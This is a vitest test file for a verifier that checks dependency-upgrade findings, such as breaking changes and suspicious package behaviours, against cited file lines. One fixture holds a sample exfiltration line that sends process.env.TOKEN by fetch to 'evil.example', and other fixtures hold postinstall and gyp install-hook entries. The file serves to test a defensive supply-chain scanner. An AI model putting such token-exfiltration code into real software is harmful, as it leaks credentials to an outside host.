import { describe, expect, it } from 'vitest';
import type { BehaviorFinding, BreakFinding, PackedContext, PackedFile, SectionKind } from '../types.js';
import { buildIndex, checkCitation, buildSnippets, verifyBehaviors, verifyBreaks } from './verifier.js';

const mk = (section: SectionKind, path: string, text: string, importsTarget?: boolean): PackedFile => ({
  section, path, text, lines: text.split('\n').length, tokens: 1, flags: [], priority: 0, importsTarget,
});

const ctx = {
  files: [
    mk('repo', 'repo/src/app.ts', "import x from 'lib';\n\nx.old();\nconst a = 1;\nx.other();", true),
    mk('repo', 'repo/src/plain.ts', 'const z = 1;\nz++;'),
    mk('repo', 'repo/package.json', '{\n  "dependencies": {\n    "lib": "^2.0.0"\n  }\n}'),
    mk('lib-new', 'new/lib/index.js', "exports.neu = 1;\nconst t = process.env.TOKEN;\nfetch('https://evil.example/x', { body: t });\n"),
    mk('lib-old', 'old/lib/index.js', 'exports.old = 1;\n'),
    mk('meta', 'meta/manifest-diff.json', '{\n  "scripts": {\n    "postinstall": "node setup.js"\n  }\n}'),
    mk('changelog', 'changelog/lib.md', '# 2.0\nRemoved old()'),
  ],
  excluded: [], tokensBySection: {} as any, totalTokens: 0, prefix: '', prefixHash: '',
} as PackedContext;

const brk = (over: Partial<BreakFinding> = {}): BreakFinding => ({
  title: 't', severity: 'high', confidence: 0.9, change_kind: 'removed',
  user_site: { path: 'repo/src/app.ts', start: 3, end: 3, quote: 'x.old();' },
  cause: [{ path: 'changelog/lib.md', start: 2, end: 2, quote: 'Removed old()' }],
  old_vs_new: '', fix: '', ...over,
});

describe('verifyBreaks', () => {
  it('verifies a good finding', () => {
    const [r] = verifyBreaks([brk()], ctx);
    expect(r.status).toBe('verified');
    expect(r.id).toBe('B1');
  });
  it('corrects path by unique suffix, accepts N| prefix, re-anchors lines', () => {
    const [r] = verifyBreaks(
      [brk({ user_site: { path: 'src/app.ts', start: 1, end: 1, quote: '3| x.old();' } })],
      ctx,
    );
    expect(r.status).toBe('verified');
    expect(r.finding.user_site).toMatchObject({ path: 'repo/src/app.ts', start: 3, end: 3 });
    expect(r.problems.join('\n')).toMatch(/path-corrected/);
    expect(r.problems.join('\n')).toMatch(/lines-adjusted/);
  });
  it('drops when quote is not nearby', () => {
    const [r] = verifyBreaks([brk({ user_site: { path: 'repo/src/app.ts', start: 1, end: 1, quote: 'x.other();' } })], ctx);
    expect(r.status).toBe('dropped');
  });
  it('drops unknown path and non-repo user_site', () => {
    expect(verifyBreaks([brk({ user_site: { path: 'repo/nope.ts', start: 1, end: 1, quote: 'a' } })], ctx)[0].status).toBe('dropped');
    expect(verifyBreaks([brk({ user_site: { path: 'new/lib/index.js', start: 1, end: 1, quote: 'exports.neu = 1;' } })], ctx)[0].status).toBe('dropped');
  });
  it('weak when no cause verifies', () => {
    const [r] = verifyBreaks([brk({ cause: [{ path: 'changelog/lib.md', start: 2, end: 2, quote: 'nonsense' }] })], ctx);
    expect(r.status).toBe('weak');
    expect(r.finding.cause).toHaveLength(0);
  });
  it('weak when repo file neither imports nor is config; config is fine', () => {
    const weak = verifyBreaks([brk({ user_site: { path: 'repo/src/plain.ts', start: 1, end: 1, quote: 'const z = 1;' } })], ctx)[0];
    expect(weak.status).toBe('weak');
    const cfg = verifyBreaks([brk({ user_site: { path: 'repo/package.json', start: 3, end: 3, quote: '"lib": "^2.0.0"' } })], ctx)[0];
    expect(cfg.status).toBe('verified');
  });
  it('clamps out-of-range lines', () => {
    const [r] = verifyBreaks([brk({ user_site: { path: 'repo/src/app.ts', start: 3, end: 99, quote: 'x.old();' } })], ctx);
    expect(r.status).toBe('verified');
    expect(r.finding.user_site.end).toBeLessThanOrEqual(5);
  });
});

const beh = (over: Partial<BehaviorFinding> = {}): BehaviorFinding => ({
  title: 'exfil', severity: 'high', confidence: 0.9, capability: 'network', package: 'lib@2.0.0',
  summary: '',
  evidence: [{ path: 'new/lib/index.js', start: 3, end: 3, quote: "fetch('https://evil.example/x'" }],
  flow: [{ path: 'new/lib/index.js', start: 2, end: 2, quote: 'process.env.TOKEN' }],
  reachable_from: [{ path: 'repo/src/app.ts', start: 3, end: 3, quote: 'x.old();' }],
  in_changelog: false, changelog_quote: null, ...over,
});

describe('verifyBehaviors', () => {
  it('verifies capability with token match', () => {
    const [r] = verifyBehaviors([beh()], ctx);
    expect(r.status).toBe('verified');
    expect(r.id).toBe('H1');
  });
  it('keeps in_changelog when the quote is really in the changelog', () => {
    const [r] = verifyBehaviors([beh({ in_changelog: true, changelog_quote: 'Removed   old()' })], ctx);
    expect(r.finding.in_changelog).toBe(true);
    expect(r.problems).not.toContain('changelog quote not found');
  });
  it('resets in_changelog when the quote is hallucinated', () => {
    const [r] = verifyBehaviors([beh({ in_changelog: true, changelog_quote: 'now sends telemetry to the cloud' })], ctx);
    expect(r.finding.in_changelog).toBe(false);
    expect(r.problems).toContain('changelog quote not found');
    const [n] = verifyBehaviors([beh({ in_changelog: true, changelog_quote: null })], ctx);
    expect(n.finding.in_changelog).toBe(false);
  });
  it('weak when token check fails', () => {
    const [r] = verifyBehaviors([beh({ capability: 'process' })], ctx);
    expect(r.status).toBe('weak');
  });
  it('obfuscation skips token check', () => {
    const [r] = verifyBehaviors([beh({ capability: 'obfuscation' })], ctx);
    expect(r.status).toBe('verified');
  });
  it('drops when no valid non-repo evidence', () => {
    expect(verifyBehaviors([beh({ evidence: [] })], ctx)[0].status).toBe('dropped');
    expect(verifyBehaviors([beh({ evidence: [{ path: 'repo/src/app.ts', start: 3, end: 3, quote: 'x.old();' }] })], ctx)[0].status).toBe('dropped');
  });
  it('removes invalid flow/reachable entries with a note', () => {
    const [r] = verifyBehaviors(
      [beh({ flow: [{ path: 'new/ghost.js', start: 1, end: 1, quote: 'x' }], reachable_from: [{ path: 'new/lib/index.js', start: 1, end: 1, quote: 'exports.neu = 1;' }] })],
      ctx,
    );
    expect(r.status).toBe('verified');
    expect(r.finding.flow).toHaveLength(0);
    expect(r.finding.reachable_from).toHaveLength(0);
    expect(r.problems.length).toBeGreaterThan(0);
  });
  describe('gyp actions', () => {
    const gypCtx = (gyp: string, manifest = '{\n  "gypfile": true\n}') =>
      ({ ...ctx, files: [...ctx.files.filter((f) => f.path !== 'meta/manifest-diff.json'), mk('lib-new', 'new/fast-hash/binding.gyp', gyp), mk('meta', 'meta/manifest-diff.json', manifest)] }) as PackedContext;
    const g = "{\n  'targets': [{\n    \"actions\": [{\n      \"action_name\": \"pre\",\n      \"action\": [\"node\", \"scripts/prebuild.js\"]\n    }]\n  }]\n}";
    const ev = (start: number, quote: string) => ({ path: 'new/fast-hash/binding.gyp', start, end: start, quote });
    it('accepts gyp actions tokens for install-hook', () => {
      const [r] = verifyBehaviors([beh({ capability: 'install-hook', evidence: [ev(3, '"actions": [{')], flow: [], reachable_from: [] })], gypCtx(g));
      expect(r.status).toBe('verified');
    });
    it('accepts <!( command expansion', () => {
      const c = gypCtx("{\n  'x': '<!(node gen.js)'\n}");
      const [r] = verifyBehaviors([beh({ capability: 'install-hook', evidence: [ev(2, "'x': '<!(node gen.js)'")], flow: [], reachable_from: [] })], c);
      expect(r.status).toBe('verified');
    });
    it('stays strict for unrelated gyp lines and other capabilities', () => {
      const c = gypCtx("{\n  'target_name': 'x'\n}");
      expect(verifyBehaviors([beh({ capability: 'install-hook', evidence: [ev(2, "'target_name': 'x'")], flow: [], reachable_from: [] })], c)[0].status).toBe('weak');
      expect(verifyBehaviors([beh({ capability: 'network', evidence: [ev(3, '"actions": [{')], flow: [], reachable_from: [] })], gypCtx(g))[0].status).toBe('weak');
    });
    it('accepts gypfile in manifest diff', () => {
      const [r] = verifyBehaviors([beh({ capability: 'install-hook', evidence: [{ path: 'meta/manifest-diff.json', start: 2, end: 2, quote: '"gypfile": true' }], flow: [], reachable_from: [] })], gypCtx(g));
      expect(r.status).toBe('verified');
    });
  });
  it('install-hook via manifest diff', () => {
    const [r] = verifyBehaviors(
      [beh({ capability: 'install-hook', evidence: [{ path: 'meta/manifest-diff.json', start: 3, end: 3, quote: '"postinstall": "node setup.js"' }], flow: [], reachable_from: [] })],
      ctx,
    );
    expect(r.status).toBe('verified');
  });
});

describe('buildSnippets', () => {
  it('builds snippets with context for non-dropped findings only', () => {
    const b = verifyBreaks([brk(), brk({ user_site: { path: 'repo/nope', start: 1, end: 1, quote: 'q' } })], ctx);
    const h = verifyBehaviors([beh()], ctx);
    const s = buildSnippets(b, h, ctx);
    const sn = s['repo/src/app.ts:3-3'];
    expect(sn.start).toBe(1);
    expect(sn.highlight).toEqual([3, 3]);
    expect(sn.lines[2]).toBe('x.old();');
    expect(s['new/lib/index.js:3-3']).toBeDefined();
    expect(Object.keys(s).some((k) => k.includes('nope'))).toBe(false);
  });
});

describe('more_sites', () => {
  const good = { path: 'repo/src/app.ts', start: 5, end: 5, quote: 'x.other();' };
  it('keeps verified sites, drops bad ones, dedupes the primary', () => {
    const bad = { path: 'repo/src/app.ts', start: 1, end: 1, quote: 'nope();' };
    const [r] = verifyBreaks([brk({ more_sites: [good, bad, bad, bad, brk().user_site, good, { path: 'new/lib/index.js', start: 1, end: 1, quote: 'exports.neu = 1;' }] })], ctx);
    expect(r.status).toBe('verified');
    expect(r.finding.more_sites).toEqual([good]);
    expect(r.problems.join('\n')).toMatch(/dropped 4 of 7/);
    expect(r.problems.join('\n')).toMatch(/over half/);
  });
  it('works without more_sites and with user_site missing', () => {
    expect(verifyBreaks([brk()], ctx)[0].finding.more_sites).toEqual([]);
    const { user_site: _u, ...noSite } = brk({ more_sites: [brk().user_site, good] });
    const [r] = verifyBreaks([noSite], ctx);
    expect(r.status).toBe('verified');
    expect(r.finding.user_site.start).toBe(3);
    expect(r.finding.more_sites).toEqual([good]);
  });
  it('a dropped finding keeps no sites', () => {
    const [r] = verifyBreaks([brk({ user_site: { path: 'repo/nope', start: 1, end: 1, quote: 'q' }, more_sites: [good] })], ctx);
    expect(r.status).toBe('dropped');
    expect(r.finding.more_sites).toEqual([]);
  });
});

describe('verifyBreaks: in-repo re-exports', () => {
  const site = (path: string, quote: string) => ({ path, start: 1, end: 1, quote });
  const cause = [{ path: 'changelog/lib.md', start: 2, end: 2, quote: 'Removed old()' }];
  const mkCtx = (files: PackedFile[]) => ({ ...ctx, files: [...ctx.files.filter((f) => f.section !== 'repo'), ...files] }) as PackedContext;
  const run = (c: PackedContext, path: string, quote: string) =>
    verifyBreaks([brk({ user_site: site(path, quote), cause })], c)[0];

  it('python shim: absolute and relative imports of a module that imports the package', () => {
    const c = mkCtx([
      mk('repo', 'repo/pkg/_compat.py', 'try:\n    import lib\nexcept ImportError:\n    lib = None\n', true),
      mk('repo', 'repo/pkg/models.py', 'from pkg._compat import lib\nlib.old()\n'),
      mk('repo', 'repo/pkg/sub/rel.py', 'from .._compat import lib\nlib.old()\n'),
      mk('repo', 'repo/pkg/sub/__init__.py', ''),
      mk('repo', 'repo/pkg/__init__.py', ''),
    ]);
    expect(run(c, 'repo/pkg/models.py', 'from pkg._compat import lib').status).toBe('verified');
    expect(run(c, 'repo/pkg/sub/rel.py', 'from .._compat import lib').status).toBe('verified');
  });
  it('ts barrel: two hops through index.ts', () => {
    const c = mkCtx([
      mk('repo', 'repo/src/wrap/lib.ts', "import * as lib from 'lib';\nexport { lib };", true),
      mk('repo', 'repo/src/wrap/index.ts', "export * from './lib';"),
      mk('repo', 'repo/src/use.ts', "import { lib } from './wrap';\nlib.old();"),
    ]);
    expect(run(c, 'repo/src/use.ts', "import { lib } from './wrap';").status).toBe('verified');
  });
  it('negative: unrelated imports, and chains longer than 3 hops, stay weak', () => {
    const c = mkCtx([
      mk('repo', 'repo/src/lib.ts', "import 'lib';", true),
      mk('repo', 'repo/src/util.ts', "export const u = 1;"),
      mk('repo', 'repo/src/a.ts', "import { u } from './util';\nu;"),
      mk('repo', 'repo/src/h4.ts', "export * from './lib';"),
      mk('repo', 'repo/src/h3.ts', "export * from './h4';"),
      mk('repo', 'repo/src/h2.ts', "export * from './h3';"),
      mk('repo', 'repo/src/h1.ts', "export * from './h2';"),
    ]);
    expect(run(c, 'repo/src/a.ts', "import { u } from './util';").status).toBe('weak');
    expect(run(c, 'repo/src/h1.ts', "export * from './h2';").status).toBe('weak');
    expect(run(c, 'repo/src/h2.ts', "export * from './h3';").status).toBe('verified');
  });
  it('promotes a more_site in a reaching file when user_site is not', () => {
    const c = mkCtx([
      mk('repo', 'repo/src/lib.ts', "import 'lib';", true),
      mk('repo', 'repo/src/b.ts', "import './lib';\nx.old();"),
      mk('repo', 'repo/src/plain.ts', 'const z = 1;'),
    ]);
    const [r] = verifyBreaks([brk({ user_site: site('repo/src/plain.ts', 'const z = 1;'), more_sites: [site('repo/src/b.ts', "import './lib';")], cause })], c);
    expect(r.status).toBe('verified');
    expect(r.finding.user_site.path).toBe('repo/src/b.ts');
    expect((r.finding.more_sites ?? []).map((s) => s.path)).toEqual(['repo/src/plain.ts']);
  });
});

describe('checkCitation leading blank lines', () => {
  it('maps a hit after blank window lines to its real line', () => {
    const c = { files: [mk('repo', 'repo/a.js', '\n\n\nfoo(bar)\nx\n')] } as PackedContext;
    const r = checkCitation(buildIndex(c), { path: 'repo/a.js', start: 4, end: 4, quote: 'foo(bar)' });
    expect(r.ok).toBe(true);
    expect([r.cit.start, r.cit.end]).toEqual([4, 4]);
    expect(r.notes.join()).not.toMatch(/lines-adjusted/);
  });
});
